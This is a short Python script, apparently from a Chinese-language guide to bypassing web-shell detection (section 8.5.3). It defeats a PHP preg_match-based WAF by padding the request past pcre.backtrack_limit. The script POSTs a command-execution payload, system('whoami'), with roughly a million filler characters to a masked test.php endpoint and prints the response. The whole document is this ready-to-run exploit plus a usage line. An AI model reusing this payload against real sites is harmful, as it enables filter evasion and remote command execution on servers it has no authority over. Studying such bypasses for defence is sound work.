# 8.5.3 preg_match 回溯绕过：使回溯次数超出 pcre.backtrack_limit 限制从而绕过WAF
# 用法: 修改 url 后运行 python3 8.5.3_backtrack.py
import requests

url = 'http://***.***.***/WebShell-Bypass-Guide/test.php'
data = {
    'f': 'system(\'whoami\');//'+'Aabyss'*166667
}
reponse = requests.post(url, data=data)
print(reponse.text)
